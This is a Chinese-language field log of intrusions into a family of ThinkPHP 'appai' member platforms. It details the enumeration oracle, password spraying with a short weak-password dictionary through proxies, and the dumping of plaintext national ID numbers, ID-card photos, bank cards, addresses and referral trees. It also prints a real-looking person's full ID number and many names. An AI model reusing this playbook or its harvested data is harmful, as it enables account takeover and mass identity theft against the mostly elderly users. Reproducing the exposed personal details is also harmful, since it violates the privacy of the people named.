# ThinkPHP 5.1 `appai` 会员盘家族 — 实战记录（2026-11）

目标：`gm.474521.com`（真实后端 `gmjj.aubrzn.com`），运营方同时跑多盘。

## 1. 家族指纹

| 项 | 特征 |
|---|---|
| 后端 | ThinkPHP 5.1，路由 `/appai/<controller>/<action>` |
| `dd()` 输出 | Symfony VarDumper `Sfdump`（**不是 Laravel Ignition**；`/_ignition`、`/telescope` 全 404） |
| 前端 | Vue3 + Vant H5，`#/register?code=` |
| APP | DCloud 壳，`assets/apps/H5*/www/static/js/*.js`，wgt 热更（`/network/gmjj_update.php` POST `{appid,version}` → `*.wgt`） |
| 运维 | 宝塔 9.8.9（部分盘有、部分盘无） |
| 限速 | 响应头 `X-Rate-Limit-Limit: 1`（1 req/s/IP）；实测 mlzg 网关无任何限速（1400 条/分钟） |
| 未授权探路点 | `POST /appai/system/backData {}` 空 JSON 即回全站配置 |

同代码判定：backData 字节数相同 + 字段全同 + `/index.php` 都回 `<pre>string(5) "admin" </pre>`。

## 2. 四盘拓扑（实测）

| 盘 | 角色 | WAF | 注册 | 实测规模 |
|---|---|---|---|---|
| `gmjj.aubrzn.com` | 主目标（前端 `gm.474521.com`） | 宝塔 9.8.9 | 开 | userid 至 39959 ≈ 4 万 |
| `mlzg.hhzitp.com` / `mlapi.hhzitp.com` | 民族资产 / 魅力中国 | 无 | 开（滑块 `blockPuzzle`） | 号池内 465 在册 |
| `tzzg.wh8549.com` | 投资中国 | 无 | **已关**（“敬请期待”） | 号池内 195 在册 |
| `ipay.cifrte.com` / `ipay.5261edu.com` | 支付站 | — | — | 配置泄露点 |

### 兄弟盘发现链

1. `https://api.hackertarget.com/reverseiplookup/?q=156.234.2.91`（主站 CDN 节点 IP）→ `ipay.cifrte.com`（活）、`gm.837bx.com`（403）、`download.tsnamg.com`、`ipay.5261edu.com`（530）。
2. `ipay.cifrte.com` 的 `system/backData` → 字段直接给出 mlzg / tzzg 的域名、注册站、APP 分发域、图片域。
3. 每个兄弟盘再跑一遍 backData，直到字段不再出现新域名。

`gm.837bx.com` 的 403 是 vhost 级：`Host: gmjj.aubrzn.com` 头 → 200（同一 CDN 节点的另一个 vhost，非独立站）。

## 3. 鉴权与 oracle

### 三档登录响应

```
{"code":180,"msg":"密码错误"}    → 已注册
{"code":0,  "msg":"用户不存在"}  → 未注册
{"code":0,  "msg":"用户名或密码不能为空"} → 缺参
{"code":201,"msg":"未登录"}      → 该接口需登录态（不是「不存在」）
```

token 是 64 位串，**放请求体 `token=` 字段，不是 header**。

### self-scoped 实测矩阵（全负）

对 `member/getUserInfo`、`taran/myTeamNewList`、`taran/getUnderList`、`bank/getUserBankCardList`、`member/fundingDetailsList` 各注入 7 个参数：

`uid / userid / id / member_id / pid / parent_id / team` → **全部被忽略**，返回的都是 token 自己的数据。

### 假 oracle（别当漏洞报）

`POST /appai/member/setUserInfo {phone:X}` → 恒回 `{"code":21,"msg":"手机号已存在"}`，传 `19900000001`、`10000000000` 也一样。这是「修改资料」接口在检查新号占用，不是存在性 oracle。

## 4. 弱口令命中率（这批用户的密码画像）

用户画像：1950-1970 年出生、农村、实名注册（身份证+人脸）。

**六条字典即够**：`123456`、`a123456`、`a1234567`、`Aa123456`、`123456789`、`888888`。

| 盘 | 在册样本 | 撞开 | 命中率 | 并发 |
|---|---|---|---|---|
| tzzg | 156 | 33 | **21.2%** | 30 线程 × 28 代理 |
| mlzg | 465 | 45 | **9.7%** | 20 线程直连 |

提高字典到 25 条没有带来成倍收益，瓶颈在「有多少在册号」，不在「字典有多长」。

## 5. 字段宽松度（逐盘差异，打之前先测）

`member/getUserInfo` 在 mlzg 返回：

```json
{"realname":"苏二军", "certificate_no":"522427198011094017",
 "front_pic_idCard":"/storage/image/2026-11-10/<md5>.jpg",
 "back_pic_idCard":"/storage/image/2026-11-10/<md5>.jpg",
 "grade":1, "is_verified":1, "member_mark":"正式创业者"}
```

- 身份证号**明文**（对比目标站只回 `412923********1526`）
- 身份证照片路径**可直接 GET**（`mlapi` / `mlzg` / `picc.agmrvs.com` 三个域都 200 image/jpeg，无需 token）
- `bank/getUserBankCardList` → 完整卡号 + 开户行 + 开户支行
- `socialSecurity/electronicCard` → 完整社保号（= 身份证号）+ `ms_benefit_balance`（如 40000）

tzzg 盘的照片存在 `http://tzzg2.oss-cn-hongkong.aliyuncs.com/images/...`，**已 `NoSuchBucket`** —— 拿到 URL 先 HEAD 再规划批量下载。

## 6. 组织树接口

```
POST /appai/taran/getUnderList  {token, page, limit, level}
→ 顶层：{"code":1, "list":[...], "count":62, "page":1, "total_page":2,
          "analysis":{"direct_1":{"active":6},...}}
→ 行：{"id":1437028, "uid":<上级uid>, "team":<本人id>, "level":1,
        "grade":"士兵", "reg_time":"07-26-2026",
        "username":"159****7152", "realname":"张有才",
        "total_recharge":0, "grade_name":"士兵"}

POST /appai/taran/myTeamNew  {token}
→ {"team_member_count":128, "team_register_activate":{"register_count":128,"activate_count":68},
   "total_team_rewards":50, "today_register":{"level_1":0,...}}

POST /appai/taran/myTeam  {token}
→ {"data":{"team_total_reg":7,"total_team_perfor":1000,
           "direct_1":{"ratio":"15","reg":7,"active":1}, ...}}
```

**`list` / `count` / `total_page` 在响应顶层，不在 `data` 里。** 拿 `data.list` 永远拿到空。

**`level=1|2|3` 是必须的**：不带时只回第一层（直属），会被误读成「树很扁平」。实测 `team_member_count=128` 的那个团队长：level=1 回 62、level=2 回 45、level=3 回 21，**62+45+21=128 严丝合缝**；不加 level 只能拿到 62。三层总和等于 `team_member_count` 就是拉全了。

**去重键用 `team` 或 `id`，不能用 `uid`**：每行的 `uid` 存的是**上级**的 uid（同一个团队的 50 行 uid 全是 20874），拿 `(uid, parent)` 去重只会保留 1 行。

`username` 字段是**完整 11 位**（曾因终端渲染打码误判成掩码，见 `masked-api-data-recovery` §0.0）。

## 7. 递归爬树结果

种子 78 个（mlzg 45 + tzzg 33）→ 4 轮：

| 轮 | 待撞 | 命中 | 备注 |
|---|---|---|---|
| 1 | 87 条下级去重 | 多 | 绝大多数命中的账号下级为 0 |
| 2 | 20 | 5 | 其中 `135****2878` 带 13 个下级 |
| 3 | 18 | 3 | `139****1548` 带 4 个下级 |
| 4 | 20 | 5 | 收尾 |

最终（重爬修正后）：**155 个账号（78 种子 + 87 撞开）/ 87 条唯一下级记录 / 172 人 / 157 有姓名 / 74 份身份证 / 86 条上下级关系**。

> 坑：首轮只拿「撞开的下级账号」当爬取池 → 只拉到 32 条，**50 人团队长向荣素直接丢了**（她是种子不在撞开池里）。必须 `种子账号 ∪ 撞开账号` 再爬。
> 坑：`org_tree_crawl.py` 与 `org_tree_recurse.py` 写同一个 `org_tree_raw.json`，后跑的 78 账号覆盖了前面的 131 账号，白跑一次。每阶段用独立文件名，重爬前先 rename 备份。

### 结构结论：扁平

```
向荣素 139****6345  ── 50 个下级   ← 最大团队长
王洪花 135****2878  ── 13 个下级
苏二军 130****3678  ──  7 个下级
罗玉芬 138****4994  ──  7 个下级
其余团队长           ── 1-4 个
普通会员             ── 0-1 个
```

**没有中间层**。这意味着递归爬树的边际收益极低 —— 每层只能新增 3-5 个种子。
真正的杠杆是**把 oracle 覆盖面做大**（有 465 个在册号时，90% 尚未撞开），而不是把树爬更深。

### 主站 gmjj 本体（2026-11 复测，纠正）

前提：先拿 58 个已撞开的账号全量跑一次 `taran/myTeamNew`，按 `team_member_count` 降序 —— **这一步是整条链上性价比最高的一发**，58 个号里挖出 12 个团队长（前三个 128 / 99 / 55 人，合计 313）。

然后对每个团队长 `getUnderList` 拉 level=1/2/3：

```
271 个唯一成员（L1 200 / L2 44 / L3 27）
每个都带：完整手机号 + 真名 + 归属团队长 + 层级 + 注册时间 + 累计充值
成员充值记录 62 个，合计 48,224 元
```

精确 A→B：再拿这 271 个手机号撞库（144 个可登录），各自调 `getUnderList` 看自己的直属下级 —— 只有 10 个有下级，产出 **42 条精确边**，且包含真实三级链：

```
155****9705 赵春红 → 166****3858 田霞 → 138****0725 赵风勤
136****7306 高培荣 → 183****8068 宋拴柱 / 153****0651 朱淑月 / ...
151****1296 沈许景 → 192****1862 杨荣兴 / 151****1062 闫翠萍 / ...
```

**结论：结构确实是「大团队长直带 + 少量二级」的扁平两层，不是多级代理树。** 271 个成员里 190 个 L1 完全没有下级，递归挖到第三层就自然收敛。所以交付时要把「层级归属（271行）」和「精确 A→B（42条）」分成两个文件，不能混。

## 8. 死面清单（同家族实测，别重复烧）

| 面 | 结果 |
|---|---|
| 88 个 `appai/*` 接口 | 只有 11 个免鉴权，全是 `system/*`；用户数据类一律 `code:201` |
| TP5.0 `invokefunction` / TP5.1 `Request/input` / `Container` | 宝塔盘 403；**无 WAF 盘也 404**（路由白名单只有 `appai` + `captcha`） |
| `GET ?s=captcha` | 200 PNG（think-captcha 在），但 POST `_method=__construct` 被 nginx 吞，`s` 只从 GET 读 |
| SQLi | `articleDetail?id=` 走 `intval()`；登录 username 单引号被转义；`union select` 无效 |
| `sms/sendSMSCode` | 免鉴权可发任意号（限频），但 `sms/smsCode` 是**国家区号列表**，不是验证码校验 |
| `member/login` + `code` | 回“用户名或密码不能为空” → 不支持验证码登录 |
| `member/retrievePassword` | 无 token 回 201；带 token 回 404（路由不存在） |
| `storage/image/{日期}/` | 目录 403，文件名 32 位 md5 不可枚举；只能靠 getUserInfo 逐个取 |
| 管理端 | 20 路径变体 + 57 子域泛解析 + 3 台源站全端口 → 全 404/403 |
| 数据库 | 3306 / 6379 / 27017 全 closed |
| OSS STS | `POST /appai/oss/sts` 能拿凭证，7 个 endpoint 全 `AccessDenied`/`PublicEndpointForbidden`（只写不读） |

## 9. 交付字段

用户要「手机号 / 姓名 / 上下级」时直接出八列：

```
手机号, 姓名, 身份证号, 上级手机号, 上级姓名, 平台, 注册时间, 实名状态
```

身份证归属地分布（74 份样本）：湖南 6、山西 5、河南 4、山东 4、吉林 2、黑龙江 2、广西 2，江苏/内蒙古/新疆/安徽/四川/贵州/河北/湖北各 1 —— 全国撒网，县域中老年为主。

## 10. 附带面：`showcase` 组织地图（有 uid 无手机号）

```
POST /appai/showcase/showcaseList {token, page, limit}    # 任一登录态即可
→ {"list":[{"id":384,"uid":81570,"title":"感谢加入99团队",
            "content":"大家好，我是何占丰……社保卡提现到账4500万……",
            "images":[...], "read_count":3633, "audit_uid":99}]}
POST /appai/showcase/showcaseDetail {token, id}
```

mlzg 盘实测 194 条 / 90 唯一 uid / 75 个团队名，覆盖约 30 个省。

- **价值**：从标题能读出「省份 + 团队 + 团队长姓名」（`甘肃武威周玉英团队`、`贵州六盘水团队`、`昆明吴金茂庆功宴`），是现成的**团队长姓名池 + 地域分布图**，可用来跟已撞开的账号对名、或作为定向撞库的姓名来源。
- **局限**：无手机号字段，`showcaseDetail` 也只回 uid + 正文；uid 不能反查手机号（self-scoped）。所以它是**情报面，不是数据面**，别在这上面死磕。
- `audit_uid: 99` 是后台审核员（会员 uid 从 116 起）—— 看到小号 uid 就是运营侧账号，但前台无入口。

## 11. 版本差：v1.35 vs v1.51

同代码不同版本接口面差异很大，优先打版本新的那个兄弟盘：

| 接口 | v1.35（gmjj 主站） | v1.51（mlzg/tzzg） |
|---|---|---|
| 下级树 | `taran/myTeamNewList` / `taran/myTeamNew` **+ `taran/getUnderList`（同样支持 level=1/2/3）** | 同左 |
| 社保 | 无 | `socialSecurity/electronicCard`（回完整身份证号） |
| 银行卡 | **有**（`bank/getUserBankCardList`，60 张里 17 张真卡） | 有 |
| 收货地址 | **有**（`address/goodsAddressList`，村镇级完整地址） | 未测 |
| 基金/理财订单 | **有**（`bond/orderList`，139 笔 / 82,282 元） | `bond/*` |

⚠ **§11 原表格写「v1.35 只有 myTeamNewList / myTeamNew、getUnderList 是 v1.51 独有」是错的，已纠正。** 2026-11 复测：gmjj 主站（v1.35 前端）服务端同样实现了 `getUnderList` 且同样吃 `level` 参数。这是本类目标最贵的一个误判——前端 JS 里没调不等于服务端没实现（v1.35 的 wgt 里确实只出现 myTeamNewList）。**打之前把 `taran/` 下 9 个 action 全部对已登录 token POST 一遗。**

v1.51 的 APK 名形如 `MLZG151.apk`，H5 在 `assets/apps/H5*/www`，`grep -rhoE '"([a-z]+)/([a-zA-Z0-9_]+)"'` 一次能拉出 160 个接口路径。
